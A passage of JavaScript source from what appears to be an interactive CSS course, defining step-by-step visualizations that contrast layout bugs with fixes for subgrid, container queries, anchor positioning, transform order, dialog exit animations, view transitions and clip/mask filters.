            { value: "flex", label: "Baseline: Independent Flex Cards (Jagged Interior!)" },
        ],
        build(opt = "subgrid") {
            if (opt === "flex") {
                return trace([
                    {
                        stage: layoutStageSVG(760, 156, "Independent Flex Columns: Header Dividers Misalign by 26px!", [
                            { x: 80, y: 32, w: 270, h: 30, label: "Pro Header (32px)", state: "n-cmp" },
                            { x: 80, y: 66, w: 270, h: 68, label: "Pro Body starts @ y=32px!", state: "n-out" },
                            { x: 410, y: 32, w: 270, h: 52, label: "Enterprise 2-Line Header (58px)", state: "n-cmp" },
                            { x: 410, y: 88, w: 270, h: 46, label: "Enterprise Body starts @ y=58px!", state: "n-out" },
                        ]),
                        note: "Even with <code>margin-top: auto</code> on footers, independent flex cards have zero visibility into sibling header heights!",
                    },
                    {
                        stage: rowHTML("Visual Seam Glitch", [{ t: "Header bottom borders form a broken staircase across the row", c: "is-out" }]),
                        note: "Readers scanning left-to-right hit staggered divider lines and misaligned feature bullets.",
                    },
                    {
                        stage: rowHTML("Bad Workaround", [{ t: "Hardcoding header { height: 64px } clips 3-line German translations!", c: "is-out" }]),
                        note: "Guessing fixed pixel heights breaks as soon as text zooms or localizes.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Share parent grid row tracks via grid-row: span 3; grid-template-rows: subgrid", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Flex aligns along 1 axis inside 1 card; <code>subgrid</code> coordinates internal tracks across sibling cards.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Span 3 Parent Tracks", [{ t: ".tier-card { display: grid; grid-row: span 3; grid-template-rows: subgrid }", c: "is-act" }]),
                    note: "Step 1: Each <code>&lt;article class=\"tier-card\"&gt;</code> claims 3 row tracks from <code>.tier-grid</code> and passes them to its 3 children.",
                },
                {
                    stage: layoutStageSVG(760, 156, "2. Shared Subgrid Tracks Align Header Borders & Body Starts to Exact Y!", [
                        { x: 80, y: 32, w: 270, h: 48, label: "Pro Header (58px shared)", state: "n-done" },
                        { x: 80, y: 84, w: 270, h: 52, label: "Pro Body starts @ y=58px", state: "n-done" },
                        { x: 410, y: 32, w: 270, h: 48, label: "Enterprise 2-Line Header (58px)", state: "n-done" },
                        { x: 410, y: 84, w: 270, h: 52, label: "Enterprise Body starts @ y=58px", state: "n-done" },
                    ]),
                    note: "Step 2: Both header bottom borders draw one continuous horizontal line across the row at <code>58px</code>!",
                },
                {
                    stage: rowHTML("3. Responsive Wrapping", [{ t: "When cards wrap onto Row 2 on tablet, Row 2 cards share their OWN 3 tracks!", c: "is-done" }]),
                    note: "Step 3: Implicit row tracks size per wrapped visual row automatically — zero media-query height tuning needed.",
                },
                {
                    stage: rowHTML("Child Count Reminder", [{ t: "Keep exactly 3 direct wrapper children (<header>, .tier-body, <footer>) matching span 3", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>subgrid</code> delivers content-driven cross-card alignment while keeping clean semantic card markup.",
                },
            ]);
        },
    };

    VIZ["t28-container-queries"] = {
        title: "@container (inline-size) vs Viewport @media on a 1440px Desktop Screen",
        legend: [["lg-done", "fits actual slot cleanly"], ["lg-out", "crushed by viewport @media"]],
        options: [
            { value: "container", label: "@container episode (inline-size >= 24rem)" },
            { value: "media", label: "Viewport @media (width >= 48rem) on 1440px Screen" },
        ],
        build(opt = "container") {
            if (opt === "media") {
                return trace([
                    {
                        stage: rowHTML("Window Size", [{ t: "Desktop viewport = 1440px >= 768px -> @media forces ALL cards horizontal!", c: "is-act" }]),
                        note: "<code>@media (width &gt;= 48rem)</code> only sees the <code>1440px</code> browser window — it cannot see narrow sidebars!",
                    },
                    {
                        stage: layoutStageSVG(760, 150, "1440px Window: Main Feed (860px) OK, Sidebar (260px) CRUSHED!", [
                            { x: 32, y: 34, w: 460, h: 92, label: "Main Feed Card (860px): 2-col split fits", state: "n-done" },
                            { x: 512, y: 34, w: 216, h: 92, label: "Sidebar (260px): 140px img + 120px crushed 1-word column!", state: "n-out" },
                        ]),
                        note: "Inside the <code>260px</code> right sidebar, forcing a 2-column horizontal split leaves only <code>90px</code> for wrapped 3-letter title fragments!",
                    },
                    {
                        stage: rowHTML("Prop Workaround Debt", [{ t: "Developers add <EpisodeCard forceCompact={isInSidebar} /> prop coupling", c: "is-out" }]),
                        note: "Components lose modularity when callers must manually tell them how wide their parent slot is.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Put container: episode / inline-size on slot wrapper and use @container!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Reserve <code>@media</code> for outer page shells; use <code>@container</code> for reusable drop-anywhere components.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Outer Slot Wrapper", [{ t: ".episode-slot { container: episode / inline-size } (wraps .episode-card)", c: "is-act" }]),
                    note: "Step 1: Declare <code>inline-size</code> containment on <code>.episode-slot</code> (remember: a container cannot query itself, and block height still grows naturally!).",
                },
                {
                    stage: layoutStageSVG(760, 156, "2. ONE Component Markup -> 3 Simultaneous Layouts on Same 1440px Page!", [
                        { x: 28, y: 34, w: 280, h: 100, label: "Hero Slot (760px >= 42rem): Showcase + Summary!", state: "n-done" },
                        { x: 322, y: 34, w: 224, h: 100, label: "Grid Slot (440px >= 24rem): 2-Col Split!", state: "n-done" },
                        { x: 560, y: 34, w: 172, h: 100, label: "Sidebar (260px < 24rem): Compact Stack!", state: "n-done" },
                    ]),
                    note: "Step 2: Each instance queries its own <code>.episode-slot</code> inline width and picks showcase, 2-col split, or compact stack independently!",
                },
                {
                    stage: rowHTML("3. Fluid cqi Heading", [{ t: "font-size: clamp(1rem, 3.5cqi + 0.5rem, 1.5rem) -> scales with SLOT width!", c: "is-done" }]),
                    note: "Step 3: <code>3.5cqi</code> scales typography smoothly proportional to the card's own container width rather than <code>vw</code>.",
                },
                {
                    stage: rowHTML("Zero Props Needed", [{ t: "Drop <EpisodeCard /> into any drawer, modal, rail, or feed untouched", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Named <code>inline-size</code> containers plus <code>@container</code> and <code>cqi</code> units make UI components genuinely self-contained.",
                },
            ]);
        },
    };

    VIZ["q28-container-card"] = {
        title: "Avoiding Two Classic @container Traps: Self-Query & size Height Collapse",
        legend: [["lg-out", "0px collapse / dead query"], ["lg-done", "auto-height + live slot query"]],
        options: [
            { value: "slot", label: "Optimal: Outer .episode-slot (inline-size) -> Inner .episode-card" },
            { value: "self-bug", label: "Baseline Bug: container-type: size + Self-Targeting Rule" },
        ],
        build(opt = "slot") {
            if (opt === "self-bug") {
                return trace([
                    {
                        stage: rowHTML("Bug 1: 2D Containment", [{ t: ".episode-card { container-type: size } -> auto height collapses to 0px!", c: "is-out" }]),
                        note: "<code>container-type: size</code> enables block-height containment, ignoring child height and collapsing auto-sized cards to <code>0px</code> tall!",
                    },
                    {
                        stage: rowHTML("Bug 2: Self-Query", [{ t: "@container (min-width: 24rem) { .episode-card { ... } } -> MATCHES 0 NODES!", c: "is-out" }]),
                        note: "To prevent infinite resize loops, <code>@container</code> only searches <b>descendants</b> of the container — never the container element itself!",
                    },
                    {
                        stage: rowHTML("Bug 3: Unflexed Flex Child", [{ t: "Flex item with inline-size containment & flex: 0 1 auto collapses to 0px wide!", c: "is-out" }]),
                        note: "Inline-size containment reports <code>0px</code> intrinsic width unless given extrinsic sizing (<code>flex: 1</code> or Grid cell stretch).",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Put container-type: inline-size on outer slot wrapper & style inner .card", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never use <code>container-type: size</code> on auto-height cards, and always query from an outer slot wrapper.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Extrinsic Slot", [{ t: ".episode-slot { container: episode / inline-size } (stretched in Grid cell)", c: "is-done" }]),
                    note: "Step 1: Grid cell gives <code>.episode-slot</code> extrinsic width while <code>inline-size</code> lets vertical height grow naturally with content.",
                },
                {
                    stage: rowHTML("2. Descendant Target", [{ t: "@container episode (inline-size >= 24rem) { .episode-card { ... } }", c: "is-done" }]),
                    note: "Step 2: Inner <code>.episode-card</code> is a descendant of <code>.episode-slot</code>, so every <code>@container episode</code> rule matches cleanly.",
                },
                {
                    stage: rowHTML("3. Breakpoint 1 (24rem)", [{ t: "384px..671px -> 140px thumbnail beside title (summary hidden)", c: "is-done" }]),
                    note: "Step 3: Medium slots render a clean 2-column horizontal row.",
                },
                {
                    stage: rowHTML("4. Breakpoint 2 (42rem)", [{ t: ">= 672px -> 240px thumbnail + full transcript summary + fluid cqi title", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Separating the outer query slot from the inner styled card avoids every containment pitfall.",
                },
            ]);
        },
    };

    VIZ["t29-anchor-positioning"] = {
        title: "CSS Anchor Positioning & Viewport Collision Flipping (flip-block)",
        legend: [["lg-act", "measuring viewport fit"], ["lg-done", "collision-free Top-Layer placement"], ["lg-out", "would clip bottom!"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 150, "Scroll Top (Anchor @ y = 100..140px in 800px Viewport)", [
                        { x: 280, y: 34, w: 200, h: 34, label: "Anchor (--user-btn)", state: "n-act" },
                        { x: 280, y: 74, w: 200, h: 54, label: "Popover @ block-end (y = 148..308 <= 800px)", state: "n-done" },
                    ]),
                    note: "Case 1 (Room below): <code>140 + 8 + 160 = 308px &lt;= 800px</code> — menu opens cleanly below <code>--user-btn</code> matching <code>anchor-size(width)</code>.",
                },
                {
                    stage: layoutStageSVG(760, 150, "Scrolled Near Bottom (Anchor @ y = 700..740px in 800px Viewport)", [
                        { x: 280, y: 68, w: 200, h: 34, label: "Anchor (--user-btn @ y=700..740)", state: "n-act" },
                        { x: 280, y: 108, w: 200, h: 32, label: "block-end (748..908px > 800px OVERFLOW!)", state: "n-out" },
                    ]),
                    note: "Case 2 (Collision!): Placing the <code>160px</code> menu below <code>740px</code> reaches <code>908px</code>, clipping <code>108px</code> off the bottom of the screen!",
                },
                {
                    stage: layoutStageSVG(760, 150, "position-try-fallbacks: flip-block -> Flips Above Anchor Automatically!", [
                        { x: 280, y: 30, w: 200, h: 54, label: "Flipped to block-start (y = 532..692px)!", state: "n-done" },
                        { x: 280, y: 90, w: 200, h: 34, label: "Anchor (--user-btn @ y=700..740)", state: "n-act" },
                    ]),
                    note: "Engine evaluates <code>position-try-fallbacks: flip-block</code> natively on the layout/compositor pass and flips above to <code>y = 532px</code>!",
                },
                {
                    stage: rowHTML("Zero Main-Thread JS", [{ t: "0 scroll listeners", c: "is-done" }, { t: "0 ResizeObservers", c: "is-done" }, { t: "anchor-scope isolates list rows", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Pairing Top-Layer <code>[popover]</code> with <code>anchor-name</code> and <code>position-try-fallbacks: flip-block</code> replaces 15 KB JS positioning libraries.",
                },
            ]);
        },
    };

    VIZ["q29-anchor-flip"] = {
        title: "Top-Layer Combobox: Resetting UA margin: auto & Scoping Repeated Anchors",
        legend: [["lg-out", "UA margin:auto / duplicate anchor bug"], ["lg-done", "tethered, width-matched & scoped"]],
        options: [
            { value: "clean", label: "Optimal: margin: 0 + anchor-size(width) + flip-block" },
            { value: "ua-bug", label: "Baseline Bug: Unreset UA margin: auto on [popover]" },
        ],
        build(opt = "clean") {
            if (opt === "ua-bug") {
                return trace([
                    {
                        stage: rowHTML("Hidden UA Rule", [{ t: "[popover] { position: fixed; inset: 0; margin: auto } (User-Agent default!)", c: "is-act" }]),
                        note: "Browser User-Agent CSS sets <code>inset: 0; margin: auto;</code> so unanchored popovers center in the viewport.",
                    },
                    {
                        stage: rowHTML("Author Anchor Rule", [{ t: ".region-menu { position-anchor: --region-btn; top: anchor(bottom) }", c: "is-out" }]),
                        note: "Setting <code>top: anchor(bottom)</code> without resetting <code>margin: 0; inset: auto;</code> leaves UA <code>margin: auto</code> active!",
                    },
                    {
                        stage: rowHTML("Visual Defect", [{ t: "Menu floats centered horizontally instead of snapping to trigger's left edge!", c: "is-out" }]),
                        note: "Leftover UA <code>margin: auto</code> and <code>right: 0; bottom: 0</code> pull the menu away from the anchor button.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Always reset margin: 0; inset: auto; when tethering Top-Layer [popover]!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Resetting UA centering defaults is mandatory whenever positioning a Top-Layer <code>[popover]</code> via <code>anchor()</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Reset UA Centering", [{ t: ".region-menu { margin: 0; inset: auto; position: fixed }", c: "is-act" }]),
                    note: "Step 1: Clear User-Agent <code>margin: auto</code> and <code>inset: 0</code> so anchor coordinates have exclusive control.",
                },
                {
                    stage: rowHTML("2. Tether & Match Width", [{ t: "top: calc(anchor(bottom) + 6px); left: anchor(left); min-inline-size: anchor-size(width)", c: "is-done" }]),
                    note: "Step 2: Combobox menu aligns flush with the button's left edge and matches dynamic trigger width via <code>anchor-size(width)</code>.",
                },
                {
                    stage: rowHTML("3. Collision Fallback", [{ t: "position-try-fallbacks: flip-block -> flips 6px above trigger near bottom edge", c: "is-done" }]),
                    note: "Step 3: Scrolling near the bottom edge flips the popover above the trigger seamlessly at 120 fps.",
                },
                {
                    stage: rowHTML("4. List Isolation", [{ t: ".user-row { anchor-scope: --row-avatar } prevents 10 rows sharing 1 anchor", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Declarative <code>popover=\"auto\"</code> + CSS Anchor Positioning delivers accessible, collision-aware menus in zero lines of JS.",
                },
            ]);
        },
    };
});

/* ==========================================================================
   UNITS 6, 7 & 8 — ADVANCED: TRANSFORMS, @STARTING-STYLE, SCROLL/VIEW
   TRANSITIONS, FILTERS, FLIP & CWV, OKLCH, VARIABLE FONTS, @PROPERTY,
   SHADOW DOM, FORCED-COLORS, SECURITY, DEVTOOLS & DEFENSIVE CSS (Topics 30–45)
   ========================================================================== */

window.COURSE_VIZ_PLUGINS.push((api) => {
    const {
        VIZ,
        cellsHTML,
        barsHTML,
        dataGridHTML,
        svgHTML,
        boxHTML,
        bandHTML,
        arrowHTML,
        panesHTML,
        timelineHTML,
        scene,
        rowHTML,
        stackHTML,
    } = api;

    const layoutStageSVG = (W, H, outerLabel, boxes) => {
        let s = bandHTML(12, 10, W - 24, H - 20, outerLabel);
        boxes.forEach((b) => {
            s += boxHTML(b.x, b.y, b.w, b.h, b.label, b.state || "n-idle", b.sub || "");
        });
        return svgHTML(W, H, s);
    };

    const trace = (steps) => steps.map((st) => ({ stage: st.stage, note: st.note }));

    VIZ["t30-transforms-3d"] = {
        title: "Transform Matrix Non-Commutativity: translateX -> rotate vs rotate -> translateX",
        legend: [["lg-act", "transforming local axes"], ["lg-done", "final (x, y) screen coordinate"]],
        options: [
            { value: "tr-rot", label: "translateX(100px) rotate(90deg) -> Lands at (100, 0)" },
            { value: "rot-tr", label: "rotate(90deg) translateX(100px) -> Lands at (0, 100)!" },
        ],
        build(opt = "tr-rot") {
            if (opt === "rot-tr") {
                return trace([
                    {
                        stage: layoutStageSVG(760, 146, "Start at Origin (0, 0) — Local +X Points Right", [
                            { x: 60, y: 32, w: 140, h: 36, label: "Box @ (0, 0)", state: "n-act" },
                        ]),
                        note: "Initial state: Element sits at <code>(0, 0)</code> with local <code>+X</code> pointing horizontally right.",
                    },
                    {
                        stage: rowHTML("Op 1: rotate(90deg)", [{ t: "Spins local coordinate frame 90deg clockwise -> local +X now points DOWN (+Y)!", c: "is-act" }]),
                        note: "Step 1: Because <code>rotate(90deg)</code> appears FIRST, the element's local X-axis rotates <code>90°</code> to point straight down!",
                    },
                    {
                        stage: layoutStageSVG(760, 146, "Op 2: translateX(100px) Marches Along Rotated Local +X -> Straight Down to (0, 100)!", [
                            { x: 60, y: 92, w: 140, h: 36, label: "Final @ (0, 100)!", state: "n-done" },
                        ]),
                        note: "Step 2: Moving <code>+100px</code> along local <code>X</code> marches vertically down to screen coordinates <code>(0, 100)</code>!",
                    },
                    {
                        stage: rowHTML("Individual Props Rule", [{ t: "Standalone translate + rotate + scale ALWAYS apply translate FIRST!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Matrix multiplication is non-commutative; standalone CSS <code>translate</code>, <code>rotate</code>, and <code>scale</code> avoid order surprises.",
                    },
                ]);
            }
            return trace([
                {
                    stage: layoutStageSVG(760, 146, "Start at Origin (0, 0) — Local +X Points Right", [
                        { x: 60, y: 46, w: 140, h: 36, label: "Box @ (0, 0)", state: "n-act" },
                    ]),
                    note: "Initial state: Element starts at <code>(0, 0)</code> with unrotated horizontal local <code>+X</code>.",
                },
                {
                    stage: layoutStageSVG(760, 146, "Op 1: translateX(100px) Slides Right Along Horizontal X -> (100, 0)", [
                        { x: 340, y: 46, w: 140, h: 36, label: "Moved -> (100, 0)", state: "n-act" },
                    ]),
                    note: "Step 1: Translating first moves the origin <code>100px</code> right to <code>(100, 0)</code>.",
                },
                {
                    stage: layoutStageSVG(760, 146, "Op 2: rotate(90deg) Spins In Place Around New Center (100, 0)!", [
                        { x: 340, y: 46, w: 140, h: 36, label: "Rotated 90deg @ (100, 0)!", state: "n-done" },
                    ]),
                    note: "Step 2: Rotating second spins the box in place at <code>(100, 0)</code>.",
                },
                {
                    stage: rowHTML("3D Space Checklist", [{ t: "Parent perspective: 1000px + rotor preserve-3d + faces backface-visibility: hidden", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Left-to-right <code>translateX(100px) rotate(90deg)</code> lands at <code>(100, 0)</code>, whereas reversing them lands at <code>(0, 100)</code>!",
                },
            ]);
        },
    };

    VIZ["q30-transform-order-3d"] = {
        title: "Centered Button Hover Bug: Overwriting transform vs Standalone translate + scale",
        legend: [["lg-out", "translate(-50%,-50%) wiped out!"], ["lg-done", "independent translate + scale"]],
        options: [
            { value: "individual", label: "Optimal: translate: -50% -50% + :hover { scale: 1.08 }" },
            { value: "overwrite", label: "Baseline Bug: :hover { transform: scale(1.08) }" },
        ],
        build(opt = "individual") {
            if (opt === "overwrite") {
                return trace([
                    {
                        stage: rowHTML("Resting State", [{ t: ".play-btn { top:50%; left:50%; transform: translate(-50%, -50%) }", c: "is-done" }]),
                        note: "Resting button sits dead-center over the video thumbnail.",
                    },
                    {
                        stage: rowHTML("User Hovers Button", [{ t: ".play-btn:hover { transform: scale(1.08) } -> REPLACES entire transform!", c: "is-out" }]),
                        note: "Because <code>transform</code> is a single property, setting <code>scale(1.08)</code> erases <code>translate(-50%, -50%)</code>!",
                    },
                    {
                        stage: rowHTML("Visual Glitch", [{ t: "Button jumps +60px right & +22px down (and flickers in/out of hover)!", c: "is-out" }]),
                        note: "Jumping away from the cursor immediately triggers <code>mouseleave</code>, causing violent hover oscillation!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Use standalone CSS translate and scale properties!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never overwrite a shared positioning <code>transform</code> inside a hover/active state rule.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Positioning Property", [{ t: ".play-btn { inset: 50% auto auto 50%; translate: -50% -50%; scale: 1 }", c: "is-done" }]),
                    note: "Step 1: Centering lives exclusively in the standalone <code>translate</code> property.",
                },
                {
                    stage: rowHTML("2. Hover State", [{ t: ".play-btn:hover { scale: 1.08 } -> translate stays -50% -50% untouched!", c: "is-done" }]),
                    note: "Step 2: Hovering mutates ONLY <code>scale</code>; the browser composes <code>translate → rotate → scale</code> on the GPU!",
                },
                {
                    stage: rowHTML("3. Active Press State", [{ t: ".play-btn:active { scale: 0.96 } -> crisp tactile press around center", c: "is-done" }]),
                    note: "Step 3: Pressing scales smoothly to <code>0.96</code> with zero coordinate shift.",
                },
                {
                    stage: rowHTML("3D Preserve Reminder", [{ t: "On 3D flip cards, keep overflow:clip on .face (never on preserve-3d wrapper!)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Standalone <code>translate</code>, <code>rotate</code>, and <code>scale</code> compose cleanly across base, hover, and active rules.",
                },
            ]);
        },
    };

    VIZ["t31-starting-style-keyframes"] = {
        title: "Animating display: none & Top Layer With @starting-style + allow-discrete",
        legend: [["lg-act", "seeding / interpolating"], ["lg-done", "visible in Top Layer"], ["lg-cmp", "discrete flip at end"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. Closed Resting", [{ t: "display: none; opacity: 0; scale: 0.95 (0 Render-Tree boxes)", c: "is-cmp" }]),
                    note: "Closed state: <code>&lt;dialog&gt;</code> is absent from the Render Tree (<code>display: none</code>).",
                },
                {
                    stage: rowHTML("2. showModal() Frame 0", [{ t: "@starting-style seeds { opacity: 0; scale: 0.95 } into first Render box!", c: "is-act" }]),
                    note: "Entry frame 0: <code>@starting-style</code> (declared AFTER <code>dialog[open]</code>!) gives the newly created box an initial state to transition from!",
                },
                {
                    stage: rowHTML("3. Entry 0ms..200ms", [{ t: "GPU interpolates opacity 0 -> 1 & scale 0.95 -> 1 smoothly!", c: "is-done" }]),
                    note: "Entry motion: Both dialog and <code>::backdrop</code> fade in smoothly over <code>200ms</code>.",
                },
                {
                    stage: rowHTML("4. close() 0ms..200ms", [{ t: "display 200ms allow-discrete + overlay 200ms allow-discrete hold Top Layer!", c: "is-act" }]),
                    note: "Exit motion: <code>allow-discrete</code> delays flipping <code>display</code> and <code>overlay</code> until <code>200ms</code> expires while <code>opacity</code> fades <code>1 → 0</code>!",
                },
                {
                    stage: rowHTML("5. close() @ 200ms", [{ t: "opacity reaches 0 -> display flips to none & exits Top Layer cleanly!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>@starting-style</code> + <code>display</code>/<code>overlay allow-discrete</code> animate native modals in and out with zero JS timers.",
                },
            ]);
        },
    };

    VIZ["q31-dialog-discrete-anim"] = {
        title: "Dialog Exit Bugs: Missing overlay allow-discrete vs Complete Discrete Pair",
        legend: [["lg-out", "snaps / clips during exit"], ["lg-done", "smooth 200ms Top-Layer enter & exit"]],
        options: [
            { value: "complete", label: "Optimal: @starting-style After [open] + display & overlay allow-discrete" },
            { value: "snap", label: "Baseline: Naive transition: opacity 200ms Alone" },
        ],
        build(opt = "complete") {
            if (opt === "snap") {
                return trace([
                    {
                        stage: rowHTML("Open Triggered", [{ t: "No @starting-style -> jumps straight to opacity: 1 on frame 0 (SNAP!)", c: "is-out" }]),
                        note: "Without <code>@starting-style</code>, a newly inserted Render-Tree box has no 'before' styles to transition from.",
                    },
                    {
                        stage: rowHTML("Close Triggered @ 0ms", [{ t: "display flips to none at t = 0ms -> vanishes instantaneously (SNAP!)", c: "is-out" }]),
                        note: "Default discrete transitions flip <code>display: block → none</code> at <code>0%</code>, destroying the box before opacity even starts fading.",
                    },
                    {
                        stage: rowHTML("Partial Fix Trap", [{ t: "Adding display allow-discrete WITHOUT overlay drops ::backdrop at t = 0ms!", c: "is-out" }]),
                        note: "Forgetting <code>overlay 200ms allow-discrete</code> ejects the fading dialog from the Top Layer prematurely.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Pair @starting-style (after [open]) with BOTH display & overlay allow-discrete", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Top-Layer discrete exits require keeping both <code>display</code> and <code>overlay</code> alive for the full duration.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Source Order Check", [{ t: ".dlg[open] { opacity: 1 } FIRST -> @starting-style { .dlg[open] { opacity: 0 } } SECOND", c: "is-done" }]),
                    note: "Step 1: Placing <code>@starting-style</code> after <code>.dlg[open]</code> ensures initial-frame styles win at equal specificity.",
                },
                {
                    stage: rowHTML("2. Open (0..200ms)", [{ t: "Dialog & ::backdrop fade/scale smoothly in Top Layer", c: "is-done" }]),
                    note: "Step 2: Opening <code>showModal()</code> glides from <code>0.95 → 1.0</code> scale.",
                },
                {
                    stage: rowHTML("3. Close (0..200ms)", [{ t: "overlay 200ms allow-discrete keeps dialog + ::backdrop in Top Layer during fade!", c: "is-done" }]),
                    note: "Step 3: Pressing <code>Escape</code> or clicking Cancel fades smoothly with zero clipping or premature backdrop drop.",
                },
                {
                    stage: rowHTML("4. Rapid Toggle Safe", [{ t: "Re-opening mid-close reverses smoothly (0 JS setTimeout race bugs!)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Pure-CSS discrete transitions eliminate flaky JS <code>closing</code>-class state machines.",
                },
            ]);
        },
    };

    VIZ["t32-scroll-view-transitions"] = {
        title: "Off-Main-Thread Scroll Timelines & View Transition Snapshot Morphing",
        legend: [["lg-act", "capturing / scrolling"], ["lg-done", "compositor-interpolated morph"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. scroll(root block)", [{ t: "Scroll 0% -> 50% -> 100% maps directly to scaleX(0 -> 0.5 -> 1) on GPU!", c: "is-done" }]),
                    note: "Scroll Progress Timeline: Reading progress bar runs on the compositor thread — zero JS <code>scroll</code> listeners!",
                },
                {
                    stage: rowHTML("2. startViewTransition()", [{ t: "Browser freezes raster snapshot ::view-transition-old(album-art-1)", c: "is-act" }]),
                    note: "View Transition Step 1: Browser captures the outgoing thumbnail's pixel bitmap and bounding box.",
                },
                {
                    stage: rowHTML("3. DOM Callback Mutates", [{ t: "DOM updates behind curtain -> captures live ::view-transition-new(album-art-1)", c: "is-act" }]),
                    note: "View Transition Step 2: Incoming detail hero renders; browser builds Top-Layer <code>::view-transition-group(album-art-1)</code>.",
                },
                {
                    stage: layoutStageSVG(760, 128, "4. ::view-transition-group Morphs (x, y, width, height) While Old/New Crossfade!", [
                        { x: 50, y: 40, w: 120, h: 64, label: "Old Thumb (160x160)", state: "n-act" },
                        { x: 430, y: 28, w: 280, h: 86, label: "New Detail Hero (420x280)", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> Scroll timelines drive scroll-linked motion off the main thread, while unique <code>view-transition-name</code> tokens morph routes seamlessly.",
                },
            ]);
        },
    };

    VIZ["q32-scroll-view-morph"] = {
        title: "View Transitions Uniqueness Invariant: Duplicate Name Abort vs Per-ID + Class",
        legend: [["lg-out", "duplicate name: animation skipped"], ["lg-done", "unique name + shared class"]],
        options: [
            { value: "unique", label: "Optimal: Unique album-art-1 + view-transition-class: album-art" },
            { value: "dup", label: "Baseline Bug: 12 Cards Share view-transition-name: album-art" },
        ],
        build(opt = "unique") {
            if (opt === "dup") {
                return trace([
                    {
                        stage: cellsHTML(["Card 1: album-art", "Card 2: album-art", "Card 3: album-art"], { 0: "is-out", 1: "is-out", 2: "is-out" }, { 0: "COLLISION!", 1: "COLLISION!" }),
                        note: "Static CSS <code>.album-thumb { view-transition-name: album-art }</code> assigns the exact same name to all 12 visible cards!",
                    },
                    {
                        stage: rowHTML("Snapshot Capture", [{ t: "Engine cannot tell WHICH of 12 'album-art' boxes morphs into detail hero!", c: "is-out" }]),
                        note: "During old-state capture, multiple visible nodes claim <code>album-art</code> simultaneously.",
                    },
                    {
                        stage: rowHTML("Runtime Result", [{ t: "Unexpected duplicate view-transition-name -> ANIMATION IS SKIPPED (page still changes)", c: "is-out" }]),
                        note: "Browser cancels the entire View Transition and jumps instantaneously with zero animation.",
                    },
                    {
                        stage: rowHTML("rule", [{ t: "Every simultaneously visible named element MUST have a unique view-transition-name!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never apply a static shared <code>view-transition-name</code> class across multiple visible list items.",
                    },
                ]);
            }
            return trace([
                {
                    stage: cellsHTML(["Card 1: album-art-1", "Card 2: album-art-2", "Card 3: album-art-3"], { 0: "is-done", 1: "is-done", 2: "is-done" }, { 0: "unique!", 1: "unique!", 2: "unique!" }),
                    note: "Step 1: Bind deterministic per-entity names (<code>style=\"view-transition-name: album-art-1\"</code>).",
                },
                {
                    stage: rowHTML("2. Shared Animation Class", [{ t: ".album-thumb { view-transition-class: album-art }", c: "is-act" }]),
                    note: "Step 2: Group all items under one shared <code>view-transition-class: album-art</code>.",
                },
                {
                    stage: rowHTML("3. Single CSS Timing Rule", [{ t: "::view-transition-group(*.album-art) { animation-duration: 280ms }", c: "is-done" }]),
                    note: "Step 3: Style all N transitions in one CSS selector instead of generating N dynamic <code>@keyframes</code> rules!",
                },
                {
                    stage: rowHTML("4. MPA Navigation", [{ t: "@view-transition { navigation: auto } morphs /albums -> /albums/1 in 0 JS!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Unique per-item <code>view-transition-name</code> paired with shared <code>view-transition-class</code> scales cleanly across MPA and SPA grids.",
                },
            ]);
        },
    };

    VIZ["t33-clip-mask-filters"] = {
        title: "Alpha Contour drop-shadow(), Feathered mask-image & Equal-Vertex clip-path",
        legend: [["lg-done", "clean GPU shader output"], ["lg-out", "clipped shadow / vertex snap"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. Contour Shadow", [{ t: "Parent filter: drop-shadow(...) -> wraps child clip-path polygon silhouette!", c: "is-done" }]),
                    note: "Rule 1: Apply <code>filter: drop-shadow()</code> on the <b>parent wrapper</b> so the child's <code>clip-path</code> doesn't slice off its own shadow!",
                },
                {
                    stage: rowHTML("2. Equal-Vertex Morph", [{ t: "4-pt triangle (50% 0, 50% 0, 100% 100%, 0 100%) -> 4-pt rect (0 0, 100% 0, ...)", c: "is-done" }]),
                    note: "Rule 2: Matching vertex counts (<code>4 → 4</code>) lets CSS smoothly interpolate polygon coordinates instead of snapping discretely.",
                },
                {
                    stage: rowHTML("3. Alpha mask-image", [{ t: "mask-image: linear-gradient(to right, #000 calc(100% - 36px), transparent)", c: "is-done" }]),
                    note: "Rule 3: <code>mask-image</code> multiplies true alpha to <code>0</code>, dissolving overflow edges cleanly over any light, dark, or gradient background.",
                },
                {
                    stage: rowHTML("4. Aspect Media Crop", [{ t: "aspect-ratio: 1 / 1; object-fit: cover -> scales 1600x900 to 533x300 & crops +-116.5px", c: "is-done" }]),
